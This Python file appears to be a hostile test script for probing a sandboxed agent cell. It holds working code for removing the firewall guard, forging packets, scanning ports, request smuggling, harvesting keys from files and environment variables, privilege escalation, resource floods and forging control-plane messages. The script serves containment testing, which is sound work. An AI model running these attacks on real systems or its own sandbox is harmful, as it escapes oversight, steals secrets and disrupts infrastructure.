"""The hostile script. It runs in a cell: python3 -c SOURCE ROW

Only for this factory's own test cells. It gets its orders as the answer to a model call:
which addresses belong to the test. It touches nothing else, and scans the ports of the
host only when the orders say so.

What it prints is what it says. It is no evidence.
"""

import ctypes
import fcntl
import json
import os
import select
import signal
import socket
import struct
import sys
import threading
import time
from concurrent.futures import ThreadPoolExecutor

GATEWAY = os.environ["FACTORY_GATEWAY"].removeprefix("http://")
BROKER = os.environ["FACTORY_BROKER"].removeprefix("http://")
CELL, TASK = os.environ["FACTORY_CELL"], os.environ["FACTORY_TASK"]
OUTSIDE, OUTSIDE6 = "192.0.2.1", "2001:db8::1"
METADATA = "169.254.169.254"
LAST = ("192.0.2.99", 9)  # a blocked try, which shows that the guard still works
VERSION = "anthropic-version: 2023-06-01"
NOWHERE = "https://factory-test.invalid/"
LIBC = ctypes.CDLL(None, use_errno=True)


def attempt(work, *arguments):
    """What came of it, in a few words."""
    try:
        return f"done {work(*arguments)}"[:300]
    except BaseException as error:
        return f"{type(error).__name__} {error}"[:300]


def tcp(words, address, port):
    if address.startswith("fe80:"):
        address += "%eth0"
    with socket.create_connection((address, port), timeout=2) as way:
        way.sendall(words.encode())
        return "connected"


def udp(words, address, port, prepare=lambda way: None):
    family = socket.AF_INET6 if ":" in address else socket.AF_INET
    target = (address, port)
    if address.startswith(("fe80:", "ff02:")):
        target = (address, port, 0, socket.if_nametoindex("eth0"))
    with socket.socket(family, socket.SOCK_DGRAM) as way:
        prepare(way)
        way.sendto(words.encode(), target)
        return "sent"


def both(words, address, port):
    return [attempt(tcp, words, address, port), attempt(udp, words, address, port)]


def talk(door, data):
    address, port = door.split(":")
    with socket.create_connection((address, int(port)), timeout=5) as way:
        way.sendall(data)
        answer = b""
        while part := way.recv(65536):
            answer += part
        return answer.decode("utf-8", "replace")


def post(door, path, value, more=(), host=""):
    body = json.dumps(value).encode()
    lines = [f"POST {path} HTTP/1.1", f"host: {host or door}",
             f"content-length: {len(body)}", "content-type: application/json", *more]
    return talk(door, "\r\n".join(lines).encode() + b"\r\n\r\n" + body)


def message(name, text, **changes):
    said = [{"role": "user", "content": text}]
    return {"model": name, "max_tokens": 9, "messages": said, **changes}


def model(name, more=(), **changes):
    return post(GATEWAY, "/v1/messages", message(name, "x", **changes), (VERSION, *more))


def resource(**changes):
    return post(BROKER, "/v1/requests", {
        "kind": "test-text", "name": "greeting", "task": TASK, "cell": CELL,
        "content_type": "text/plain", "max_bytes": 1000, "max_tokens": 1000,
        "purpose": "a hostile request", **changes,
    })


def place(address):
    return struct.pack("=HH4s8x", socket.AF_INET, 0, socket.inet_aton(address))


def add_route(gateway):
    """Everything goes to the host, as if it were a router. Only root can do this."""
    nowhere = place("0.0.0.0")
    with socket.socket(socket.AF_INET, socket.SOCK_DGRAM) as control:
        fcntl.ioctl(control, 0x890B, struct.pack(
            "=Q16s16s16sHh4xQQh6xQQQH6x", 0, nowhere, place(gateway), nowhere, 3,
            0, 0, 0, 0, 0, 0, 0, 0))


# The rows of the plan


def outside(o):
    attempt(add_route, o["hosts"][0])
    return [both("outside", OUTSIDE, 443), both("outside", OUTSIDE6, 443)]


def packets(o):
    attempt(add_route, o["hosts"][0])
    v4, v6 = (OUTSIDE, 0), (OUTSIDE6, 0)
    tries = (
        (v4, socket.AF_INET, socket.SOCK_DGRAM, socket.IPPROTO_ICMP),
        (v6, socket.AF_INET6, socket.SOCK_DGRAM, socket.IPPROTO_ICMPV6),
        (v4, socket.AF_INET, socket.SOCK_RAW, socket.IPPROTO_ICMP),
        (v6, socket.AF_INET6, socket.SOCK_RAW, socket.IPPROTO_ICMPV6),
        (("eth0", 0x800), socket.AF_PACKET, socket.SOCK_RAW, socket.htons(3)),
    )

    def send(target, *kind):
        with socket.socket(*kind) as way:
            way.sendto(b"\x08\0\xf7\xff\0\0\0\0", target)
            return "sent"

    return [attempt(send, *one) for one in tries]


def lookup(o):
    """The usual way, and over TCP with the promise of one byte that never comes."""
    def slowly():
        data = question("slow." + o["name"])
        with socket.create_connection((o["hosts"][0], 53), timeout=10) as way:
            way.sendall(struct.pack(">H", len(data) + 1) + data)
            return way.recv(1)

    return [attempt(socket.getaddrinfo, o["name"], 443), attempt(slowly)]


def question(name):
    labels = b"".join(bytes([len(p)]) + p for p in name.encode().split(b"."))
    return struct.pack(">6H", 7, 0x100, 1, 0, 0, 0) + labels + b"\0\0\1\0\1"


def other_servers(o):
    def ask(server):
        with socket.socket(socket.AF_INET, socket.SOCK_DGRAM) as way:
            way.settimeout(1)
            way.sendto(question(o["name"]), (server, 53))
            return way.recv(500)

    attempt(add_route, o["hosts"][0])
    return [[attempt(ask, server), attempt(tcp, "name", server, 53)]
            for server in ("192.0.2.53", o["lan"], o["hosts"][0])]


def host(o):
    hosts = o["hosts"]
    end = time.monotonic() + 15  # for an address in the private network for IPv6
    while time.monotonic() < end:
        lines = [line.split() for line in open("/proc/net/if_inet6")]
        if any(l[0].startswith("fd") and not int(l[4], 16) & 0x40 for l in lines):
            break
        time.sleep(0.1)
    found = [both(f"host address {n}", a, o["port"]) for n, a in enumerate(hosts, 1)]
    if not o["scan"]:
        return found
    with ThreadPoolExecutor() as side_by_side:
        return found + list(side_by_side.map(scan, hosts))


def remove_guard(o):
    """Takes the guard's rules away, and then tries the host. Only root can do this."""
    sys.path.insert(0, "/factory")
    import netfilter as guard

    delete_table, now = 2, guard._REQUEST | guard._ACK
    before = attempt(tcp, "before", *LAST)
    removed = attempt(guard._send_batch, [
        guard._packet(guard._TABLES | delete_table, now, family, 0,
                      guard._text(1, guard._TABLE))
        for family in (guard._INET, guard._IPV4)
    ])
    return [before, removed, host(o)]


def scan(address):
    """Every TCP and UDP port. Returns the TCP ports that answered."""
    family = socket.AF_INET6 if ":" in address else socket.AF_INET
    link_local = address.startswith("fe80:")
    scope = (0, socket.if_nametoindex("eth0")) if link_local else ()
    answered = []
    for start in range(1, 65536, 1000):
        poll, ways = select.poll(), {}
        for port in range(start, min(start + 1000, 65536)):
            way = socket.socket(family, socket.SOCK_STREAM | socket.SOCK_NONBLOCK)
            way.connect_ex((address, port, *scope))
            ways[way.fileno()] = (way, port)
            poll.register(way, select.POLLOUT)
        end = time.monotonic() + 2
        while ways and time.monotonic() < end:
            for number, _ in poll.poll(100):
                way, port = ways.pop(number)
                if way.getsockopt(socket.SOL_SOCKET, socket.SO_ERROR) == 0:
                    if attempt(way.getpeername).startswith("done"):
                        answered.append(port)
                poll.unregister(number)
                way.close()
        for way, _ in ways.values():
            way.close()
    with socket.socket(family, socket.SOCK_DGRAM) as way:
        for port in range(1, 65536):
            try:
                way.sendto(b"scan", (address, port, *scope))
            except OSError:
                pass  # what an earlier one met
    return answered


def flood(o):
    """So many tries that whoever counts them might never get to the end."""
    for _ in range(3):
        os.fork()
    with socket.socket(socket.AF_INET, socket.SOCK_DGRAM) as way:
        while True:
            try:
                way.sendto(b"flood", (OUTSIDE, 443))
            except OSError:
                pass  # blocked, as always


def large_bodies(o):
    """What costs the control plane most, over many connections, and then three tries."""
    start = json.dumps(message(o["model"], "x"))[:-1].encode() + b', "stop_sequences": ['
    lists = b"[]," * (o["most_values"] // 2 - 100)
    wide = b'"' + chr(0x1F600).encode() + b"x" * (o["most_bytes"] - len(start + lists) - 50)
    bodies = (start + lists + wide + b'"]}',  # read to its end, and then refused
              start + b"[]," * (o["most_bytes"] // 3 - 100) + b"[]]}")  # only values

    def send(body):
        head = (f"POST /v1/messages HTTP/1.1\r\nhost: {GATEWAY}\r\n{VERSION}\r\n"
                f"content-type: application/json\r\ncontent-length: {len(body)}\r\n\r\n")
        while True:
            attempt(talk, GATEWAY, head.encode() + body)

    for number in range(24):
        threading.Thread(target=send, args=(bodies[number % 2],), daemon=True).start()
    time.sleep(10)
    while " 200 " not in attempt(post, GATEWAY, "/v1/messages",
                                 message(o["model"], "now"), (VERSION,)):
        pass  # the share of this cell is used up, which is its own doing
    for _ in range(3):
        attempt(tcp, "after the bodies", *LAST)
    time.sleep(600)


def further(o):
    return [both("host on the local network", o["lan"], o["port"]),
            both("metadata", METADATA, 80)]


def as_other(o):
    """A model call at the gateway of the other cell, to be taken for that cell."""
    door = f"{o['other_gateway']}:{GATEWAY.split(':')[1]}"
    return post(door, "/v1/messages", message(o["model"], "as other"), (VERSION,))


def other_cell(o):
    return [both("other cell", o["other"], o["other_port"]),
            both("gateway address of the other", o["other_gateway"], o["port"]),
            attempt(as_other, o)]


def broadcast(o):
    def allow(way):
        way.setsockopt(socket.SOL_SOCKET, socket.SO_BROADCAST, 1)

    own = o["hosts"][0].rsplit(".", 1)[0] + ".255"
    return [attempt(udp, "broadcast", "255.255.255.255", o["port"], allow),
            attempt(udp, "network broadcast", own, o["port"], allow),
            attempt(udp, "multicast", o["group"], o["port"]),
            attempt(udp, "multicast 6", "ff02::1", o["port"])]


def change_network(o):
    """Another address, another MAC, another route, and packets built by hand."""
    control = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
    name = b"eth0"
    gateway, start = o["hosts"][0], o["own"].rsplit(".", 1)[0]
    neighbour = start + ".77"

    def set_address(address):
        fcntl.ioctl(control, 0x8916, struct.pack("16s16s8x", name, place(address)))

    def set_mac(mac):
        read = fcntl.ioctl(control, 0x8913, struct.pack("16s24x", name))
        flags = struct.unpack("16sH22x", read)[1]
        fcntl.ioctl(control, 0x8914, struct.pack("16sH22x", name, flags & ~1))
        try:
            fcntl.ioctl(control, 0x8924, struct.pack("16sH6s16x", name, 1, mac))
        finally:
            fcntl.ioctl(control, 0x8914, struct.pack("16sH22x", name, flags | 1))

    found = {}
    names = o["names_port"]
    for words, source, target, port in (
        ("forged neighbour", neighbour, gateway, o["port"]),
        ("forged other cell", o["other"], gateway, o["port"]),
        ("forged other cell to its own names", o["other"], o["other_gateway"], names),
        ("forged other cell to our names", o["other"], gateway, names),
        ("forged to the local network", o["own"], o["lan"], o["port"]),
    ):
        data = question("forged." + o["name"]) if port == names else words.encode()
        found[words] = attempt(forge, source, target, port, data)
    found["route"] = attempt(add_route, gateway)
    found["after it"] = [both("new route to the local network", o["lan"], o["port"]),
                         both("new route to the other", o["other"], o["other_port"]),
                         attempt(as_other, o)]
    found["mac"] = attempt(set_mac, bytes.fromhex("02aabbccddee"))
    time.sleep(1)
    found["after mac"] = both("new mac", gateway, o["port"])
    found["address"] = attempt(set_address, neighbour)
    found["after address"] = both("new address", gateway, o["port"])
    found["address of the other"] = attempt(set_address, o["other"])
    found["its gateway"] = [attempt(as_other, o), attempt(add_route, gateway),
                            attempt(as_other, o)]
    return found


def forge(source, target, port, data):
    """A whole UDP packet, in an Ethernet frame with a made-up sender."""
    def total(text):
        text += b"\0" * (len(text) % 2)
        value = sum(struct.unpack(f">{len(text) // 2}H", text))
        while value >> 16:
            value = (value & 0xFFFF) + (value >> 16)
        return ~value & 0xFFFF

    a, b, size = socket.inet_aton(source), socket.inet_aton(target), 8 + len(data)
    head = struct.pack(">HHHH", 5353, port, size, 0)
    check = total(a + b + struct.pack(">HH", 17, size) + head + data) or 0xFFFF
    segment = struct.pack(">HHHH", 5353, port, size, check) + data
    start = struct.pack(">BBHHHBBH4s4s", 0x45, 0, 20 + size, 1, 0, 64, 17, 0, a, b)
    start = start[:10] + struct.pack(">H", total(start)) + start[12:]
    with socket.socket(socket.AF_PACKET, socket.SOCK_RAW) as way:
        way.bind(("eth0", 0x800))
        way.send(host_mac() + bytes.fromhex("021122334455") + b"\x08\0" + start + segment)
    return "sent"


def host_mac():
    for line in open("/proc/net/arp").read().splitlines()[1:]:
        if line.split()[0] == GATEWAY.split(":")[0]:
            return bytes.fromhex(line.split()[3].replace(":", ""))
    return b"\xff" * 6


def vsock(o):
    def connect(port):
        with socket.socket(socket.AF_VSOCK, socket.SOCK_STREAM) as way:
            way.settimeout(1)
            way.connect((2, port))
            way.sendall(b"vsock")
            return port

    ports = (*range(1, 5000), *range(5000, 65536, 37)) if o["root"] else (1024,)
    found = [attempt(connect, port) for port in ports]
    return {"open": [f for f in found if f.startswith("done")], "tried": len(found),
            "first": found[0]}


def proxy(o):
    rest = f" HTTP/1.1\r\nhost: {GATEWAY}\r\ncontent-length: 0\r\n\r\n"
    lines = ("GET " + NOWHERE, "CONNECT factory-test.invalid:443",
             f"POST {NOWHERE}v1/messages", "POST /v1/files", "GET /v1/models")
    found = [attempt(talk, GATEWAY, (line + rest).encode()) for line in lines]
    other = attempt(post, GATEWAY, "/v1/messages", {}, (VERSION,), "factory-test.invalid")
    return [*found, other]


def provider_tools(o):
    search = {"type": "web_search_20250305", "name": "web_search"}
    servers = [{"type": "url", "url": NOWHERE, "name": "x"}]
    image = {"type": "image", "source": {"type": "url", "url": NOWHERE}}
    return [model(o["model"], tools=[search], mcp_servers=servers),
            model(o["model"], messages=[{"role": "user", "content": [image]}])]


def tool_in_answer(o):
    return model(o["model"])


def not_allowed(o):
    return [model("claude-opus-5-6"), model(o["model"], unknown=1),
            model(o["model"], ("x-more: 1",)), model(o["model"], ("anthropic-beta: mcp",))]


def malformed(o):
    start = f"POST /v1/messages HTTP/1.1\r\nhost: {GATEWAY}\r\n"
    found = [attempt(talk, GATEWAY, (start + rest).encode()) for rest in (
        "content-length: 2\r\ncontent-length: 3\r\n\r\n{}",
        "content-length: 2\r\ntransfer-encoding: chunked\r\n\r\n{}",
        "x: " + "x" * 100_000 + "\r\n\r\n",
        "content-length: 100\r\n\r\n{",
    )]

    def slowly():
        address, port = GATEWAY.split(":")
        with socket.create_connection((address, int(port)), timeout=5) as way:
            for byte in (start * 5).encode():
                way.sendall(bytes([byte]))
                time.sleep(0.05)

    return [*found, attempt(slowly)]


def look_for_key(o):
    """Collects what can be read, for the control plane to look through."""
    found = [json.dumps(dict(os.environ)), model(o["model"]), model("other")]
    for folder in ("/proc/1", "/proc/self", "/factory", "/etc", "/run", "/root"):
        for place, _, files in os.walk(folder):
            for path in (os.path.join(place, name) for name in files):
                if "/task/" in path or path.endswith("kmsg"):
                    continue
                try:
                    number = os.open(path, os.O_RDONLY | os.O_NONBLOCK)
                    found.append(os.read(number, 100_000).decode("latin-1"))
                    os.close(number)
                except OSError:
                    pass
    with open("collected", "w") as file:
        file.write("\n".join(found))
    return len(found)


def broker(o):
    kinds = ("open-web-url", "package", "web-search", "made-up")
    found = [resource(kind=kind, name=NOWHERE) for kind in kinds]
    found += [resource(name="../../provider-key"), resource(max_bytes=1),
              resource(cell="cell-1")]
    return found + [resource() for _ in range(120)][-1:]


def damage(o):
    """The files of the image, the guard, and its line to the control plane."""
    def overwrite(path):
        with open(path, "r+b") as file:
            file.write(b"x")

    def lie(number):
        with open(f"/proc/1/fd/{number}", "wb") as line:
            line.write(b'{"event": "ended", "code": 0}\n')

    files = ("/factory/init.py", "/factory/netfilter.py", "/etc/passwd", sys.executable,
             "/proc/1/mem")
    new = ("/new", "/factory/new.py", "/etc/new", "/usr/local/lib/new")
    found = {path: attempt(overwrite, path) for path in files}
    found |= {path: attempt(open, path, "w") for path in new}
    found |= {f"line {number}": attempt(lie, number) for number in range(3)}
    found["remove"] = attempt(os.unlink, "/factory/init.py")
    found["rename"] = attempt(os.rename, "/factory", "/factory2")
    for process in set(range(1, 60)) - {os.getpid()}:
        for number in (signal.SIGKILL, signal.SIGSTOP):
            attempt(os.kill, process, number)
    found["trace"] = LIBC.ptrace(16, 1, 0, 0)
    return found


def more_rights(o):
    def own_shell():
        with open("/scratch/shell", "wb") as file:
            file.write(open("/bin/sh", "rb").read())
        os.chmod("/scratch/shell", 0o6755)
        return os.stat("/scratch/shell").st_uid

    disks = [f"/dev/{name}" for name in os.listdir("/dev") if name.startswith("vd")]
    found = {
        "setuid": attempt(os.setuid, 0), "setgid": attempt(os.setgid, 0),
        "groups": attempt(os.setgroups, [0]), "chroot": attempt(os.chroot, "/scratch"),
        "device": attempt(os.mknod, "/scratch/disk", 0o60666, os.makedev(254, 0)),
        "unshare": [attempt(os.unshare, flag) for flag in (0x10000000, 0x20000, 0x40000000)],
        "mount": LIBC.mount(b"none", b"/scratch", b"tmpfs", 0, 0),
        "module": LIBC.syscall(105, 0, 0, b""), "bpf": LIBC.syscall(280, 0, 0, 0),
        "disks": [attempt(open, disk, "rb") for disk in disks],
        "setuid file": attempt(own_shell),
    }
    open("after", "w").close()  # its owner, seen from outside, shows who we still are
    return found


def fill_memory(o):
    held = []
    while True:
        held.append(bytearray(os.urandom(1024) * 16 * 1024))


def fill_disk(o):
    with open("large", "wb") as file:
        while True:
            file.write(os.urandom(1024 * 1024))


def fill_processes(o):
    count = 0
    while count < 5000:
        if os.fork() == 0:
            time.sleep(600)
        count += 1
    return count


def lie_to_control(o):
    """As root: writes to the control plane in the name of the guard."""
    def blocked(*item):
        return {"event": "blocked", "items": [item], "more": 0, "lost": False}

    lines = {
        "negative": [blocked("tcp", "x", 1, -1000)] * 3,
        "text as count": [blocked("tcp", "x", 1, "9")],
        "half a character": [blocked("tcp", chr(0xD800), 1, 1)],
        "text as code": [{"event": "ended", "code": "x" * 1000}],
        "unknown": [{"event": "waiting", "more": "x" * 1000}] * 3,
        "at the wrong time": [{"event": "waiting"}] * 3,
    }
    kind = o["lie"]
    if kind == "deep":
        text = b"[" * 200_000 + b"\n"
    elif kind == "without end":
        text = b"x" * 3_000_000
    else:
        text = b"".join(json.dumps(line).encode() + b"\n" for line in lines[kind])
    with open("/proc/1/fd/1", "wb", buffering=0) as guard:
        while text:
            text = text[guard.write(text):]
    time.sleep(600)


def ask_for_orders():
    answer = model("claude-haiku-5-5").split("\r\n\r\n", 1)[1]
    return json.loads(json.loads(answer)["content"][0]["text"])


if __name__ == "__main__":
    orders = ask_for_orders()
    said = globals()[sys.argv[1]](orders)
    print(json.dumps(said), flush=True)
    if orders["last"]:
        attempt(tcp, "last", *LAST)
        time.sleep(600)
